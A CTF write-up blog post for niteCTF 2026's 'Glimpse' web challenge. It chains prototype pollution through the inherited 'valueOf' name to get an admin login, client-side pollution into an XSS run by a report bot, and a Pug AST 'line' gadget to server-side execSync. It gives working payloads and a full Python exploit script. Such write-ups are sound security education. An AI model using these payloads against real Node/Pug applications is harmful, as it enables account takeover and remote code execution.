---
title: niteCTF 2026 — Glimpse
date: 2026-12-18
summary: Practice run for NorthPole CTF — chaining prototype pollution, an XSS-via-bot, and a Pug AST gadget into RCE on a 600-point web challenge.
cover: images/covers/nitectf-2026-glimpse.png
tech: Node.js, Express, Pug, Prototype Pollution
event: niteCTF 2026
members: Sujatx
---

I've mostly done THM rooms before this — one bug, maybe one pivot, and you're root. Glimpse is a 600-point web challenge from niteCTF 2026, and it's on a different level: four separate bugs across the server and the browser, chained together, and I spent most of my time stuck on the wrong half of the gadget before it clicked.

## Challenge

An Express app styled as a Hatsune-Miku "aura card" diary. Register, log in, set a theme, get a public card, and there's a locked admin page nobody but a bot can reach.

Target: `https://glimpse-a123c91b11551481.challsa.nitectf.com`.
Flag format: `nite{...}`.

## Recon

- `/` — landing page. Logged in, it embeds `window.__USER__ = { username: "<me>", isAdmin: false };` in an inline `<script>` block.
- `/register`, `/login`, `/logout` — standard session auth, `connect.sid` cookie.
- `/theme` — a GET endpoint that takes dot-path keys like `/theme?accent=slate` and writes them into my own theme object.
- `/profile/<user>` — reads `users[username]` directly. Hitting `/profile/__proto__`, `/profile/toString`, or `/profile/hasOwnProperty` all throw 500, which means the users store is a plain `{}` and the lookup is unguarded.
- `/gallery`, `/feed` — publicly rendered card HTML. I missed `/feed` on the first pass because my fuzz wordlist didn't have it.
- `/admin` — always `{"error":"curator bot only"}`, HTTP 403.
- `/report` — also missing from my first wordlist. Takes JSON and reports a URL to a headless curator bot.

Registering `__proto__`, `constructor`, `toString`, `valueOf`, or any other `Object.prototype` method name as a username returns `taken=system`. `curator`, `bot`, `admin`, `FLAG`, `flag`, `root` are pre-seeded and return `taken=1` — those accounts exist, and I only get in with the right password.

`/theme`'s filter is narrow: it rejects only the three literal segments `__proto__`, `constructor`, and `prototype`, renaming them to `__unsafe$<x>` instead of dropping the write. Everything else goes through, including inherited-method names:

```
GET /theme?__proto__.x=blocked        → stored as __unsafe$__proto__
GET /theme?toString.isAdmin=true      → stored as a real toString: { isAdmin: "true" }
GET /theme?valueOf.password=hunter2   → stored as a real valueOf:   { password: "hunter2" }
```

The filter catches the obvious keywords and lets every `Object.prototype` method name slip through.

## Solve

### 1. The wrong gadget: toString

I went straight at `toString`. The pattern I had in mind was terjanq's "Positive Players" writeup from justCTF 2025: a deep-merge that checks `key in target`, finds that `toString` is already "in" the target because every object inherits it, and `Object.assign`s the attacker's payload onto `Object.prototype.toString`. Every object in the process then inherits whatever you wrote.

I polluted it, then tried logging in as `toString` with every password shape I could think of — empty string, missing field, `null`, `[]`, `{}`, boolean, zero. Every one bounced back to `/login`. I registered a fresh second account to check whether `Object.prototype` had actually changed, and its theme came back clean. That looked like a true negative, and I spent too long treating it as one.

It was a false negative. I was testing the wrong gadget, and reading another account's theme doesn't tell you anything about a pollution that only a specific call site reads.

### 2. The right gadget: valueOf

`GET /theme?valueOf.password=<pw>&valueOf.username=valueOf&valueOf.isAdmin=true&valueOf.theme.accent=slate` merges into my theme. The merge recurses into `target.valueOf`, which has no own key, so the lookup returns `Object.prototype.valueOf`. It then does `Object.assign(Object.prototype.valueOf, { password: "<pw>", username: "valueOf", isAdmin: "true", theme: {...} })` — and that sticks on the shared inherited function for the life of the process.

Logging in:

```
POST /login
Content-Type: application/x-www-form-urlencoded

username=valueOf&password=<same pw>
```

The handler reads `users["valueOf"]`. There's no own `"valueOf"` key, so the lookup walks the prototype and gets the polluted function back. Its `.password` matches, the compare passes, and `req.session.username = "valueOf"`.

`GET /` now shows `window.__USER__ = { username: "valueOf", isAdmin: true };`. The curator corner appears on the page.

Why `valueOf` and not `toString`? Both pollute the same way, but the login handler seems to coerce the user record (probably a `user.toString()` somewhere) before the password compare, which breaks once `toString` is a function holding my data instead of the default one. `valueOf` has no equivalent coercion in that path, so the record survives long enough for the compare to run.

### 3. XSS on a card, served to the bot

Being `isAdmin: true` isn't enough — `GET /admin` and `POST /admin/publish` still answer `{"error":"curator bot only"}`. That side of the app is locked to a specific headless worker, and spoofing user agents, origins, and forwarded-IP headers does nothing.

`/report` is how you reach it. Two things I didn't know going in: it wants a JSON `url` key, not `path` (`{"path":"..."}` returns 400 regardless of the path; `{"url":"..."}` returns `{"ok":true}`), and the reporter has to be an admin — plain accounts get `{"error":"curators only"}`, which is why the `valueOf` login mattered.

The same merge bug is in `/js/profile.js` on the client. It parses `location.hash` into a theme object with the same three-key filter, and the badge renderer does:

```js
document.getElementById('badge').innerHTML = _s(_t.badgeName || 'valueOf');
// where _s(n) = _r[n] && _r[n].html, with _r = {}
```

`_r['valueOf']` resolves through the prototype chain. Polluting `Object.prototype.valueOf.html` on the client means that read returns my function, and `.html` goes straight into `innerHTML`.

```
#theme={"valueOf":{"html":"<img src=x onerror=\"<JS>\">"}}
```

Reported as:

```
POST /report
Content-Type: application/json

{"url":"/profile/<clean card>#theme=<url-encoded JSON above>"}
```

A fragment never reaches the server, but the bot's browser applies it on load. It visits the profile, `profile.js` runs, the client-side pollution fires, and the badge renderer drops my `<img>` into the DOM. `onerror` runs with the bot's cookies.

### 4. Curator console to RCE

From inside the bot's session, `/admin/publish` is reachable. It deep-merges the JSON body into the next card's config without filtering nested prototype keys, then renders that config with Pug.

```json
{
  "status": "a2-rce",
  "channel": "rce",
  "card": {
    "constructor": {
      "prototype": {
        "block": {
          "type": "Text",
          "line": "1;pug_html+=global.process.mainModule.require('child_process').execSync('sh -c \\'cat /flag* 2>/dev/null\\'').toString();//",
          "val": "x"
        }
      }
    }
  }
}
```

`card.constructor.prototype.block = {...}` walks into `Object.prototype` and writes an AST-node-shaped object under `block`. Every object in the process now inherits it, Pug included while it renders.

The inner object is a Pug AST node. Pug's compiler stamps a node's `line` number straight into the generated function as a debug-line annotation — normally a harmless integer. Make `line` a string like `1;<expression>;//` and the compiler writes that expression into the compiled JavaScript as-is. `pug_html` is the internal output buffer, so appending `execSync(...).toString()` to it puts command output directly into the rendered page. `val: "x"` is there only because the Text visitor reads `.val` before the line annotation — omit it and it throws at compile time.

The compiled template runs server-side with the Node process's privileges, runs `cat /flag*`, and the output lands in `pug_html` — the next manifest `/feed` serves.

## Flag

`/feed` returns `{"manifest":"<HTML>", "renderedAt":"<iso>", "tick":<int>}`. A tick or two after the report goes through, the manifest changes:

```html
<div class="aura-card">...
 <h2 class="aura-card-mood">a2-rce
   nite{th1s_1s_h0w_1t_3nds_g00dn1t3_i1_w@s_g00d_09853aea}
   nite{th1s_1s_h0w_1t_3nds_g00dn1t3_i1_w@s_g00d_09853aea}/flag
   x</h2>
...
```

It repeats because the polluted `.block` is read in multiple spots during the render. `a2-rce` is the `status` field from the publish payload; the trailing `/flag x` is the shell output plus the `val:"x"` that follows the injection.

```
nite{th1s_1s_h0w_1t_3nds_g00dn1t3_i1_w@s_g00d_09853aea}
```

The suffix differs per deploy — the published writeup at `blog.worldsw.dev/nitectf-2026-glimpse/` landed on `837e8266`, mine on `09853aea`.

## Minimal exploit

```python
import json, re, time, random, string, urllib.parse, requests

BASE = "https://glimpse-a123c91b11551481.challsa.nitectf.com"
rand = lambda p: f"{p}_{''.join(random.choices(string.ascii_lowercase+string.digits,k=8))}"

sA, sAdmin, sC = requests.Session(), requests.Session(), requests.Session()
au, ap = rand("att"), rand("pw")
vpw     = rand("vpw")
cu, cp  = rand("card"), rand("cpw")

sA.post(f"{BASE}/register", data={"username":au,"password":ap}, allow_redirects=False)
sA.get(f"{BASE}/theme", params=[
    ("valueOf.password", vpw),
    ("valueOf.username", "valueOf"),
    ("valueOf.isAdmin", "true"),
    ("valueOf.theme.accent", "slate"),
], allow_redirects=False)

sAdmin.post(f"{BASE}/login", data={"username":"valueOf","password":vpw}, allow_redirects=False)
sC.post(f"{BASE}/register", data={"username":cu,"password":cp}, allow_redirects=False)

rce = ("1;pug_html+=global.process.mainModule.require('child_process')"
       ".execSync(\"sh -c 'cat /flag* 2>/dev/null'\").toString();//")
publish = {"status":"a2-rce","channel":"rce",
           "card":{"constructor":{"prototype":{"block":{"type":"Text","line":rce,"val":"x"}}}}}

xss = ("fetch('/admin/publish',{method:'POST',"
       "headers:{'Content-Type':'application/json'},"
       f"body:{json.dumps(json.dumps(publish))}" "})")
frag = "#theme=" + urllib.parse.quote(json.dumps(
    {"valueOf":{"html": f"<img src=x onerror=\"{xss.replace(chr(34),'&quot;')}\">"}}
))

sAdmin.post(f"{BASE}/report",
            headers={"Content-Type":"application/json"},
            data=json.dumps({"url": f"/profile/{cu}{frag}"}))

for _ in range(20):
    time.sleep(3)
    m = re.search(r"nite\{[^}]+\}", requests.get(f"{BASE}/feed").json().get("manifest",""))
    if m:
        print(m.group(0)); break
```

Runs in under a minute end to end.

## Things I learned

A three-key filter around a `deepMerge` with an `in`-operator probe isn't a defence. Every object in JavaScript inherits `toString`, `valueOf`, `hasOwnProperty`, `__defineGetter__`, and the rest of `Object.prototype` — those names aren't reserved from the user's point of view, and the merge recurses into any of them.

Pug's debug-line annotation treats the AST `line` field as a safe integer, which is only true while nothing else can write a string there. One `deepMerge` into the config object upstream of the compiler turns a decorative field into arbitrary code.

Cross-user side channels are a weak signal for prototype pollution. My "fresh account's theme is clean" test answered the wrong question — pollution of `toString` or `valueOf` is only visible from the specific call sites that read those names, and reading another user's theme isn't one of them. The right question was "what does `users['valueOf']` return now."

Wordlists matter. I had the gadget in hand for an hour before I knew `/report` or `/feed` existed, because my fuzzer didn't have them. `feed`, `report`, `publish`, `submit`, `bot`, `curator` are going in my wordlist now.

This one took a lot longer than anything I'd solved on THM. Worth it.
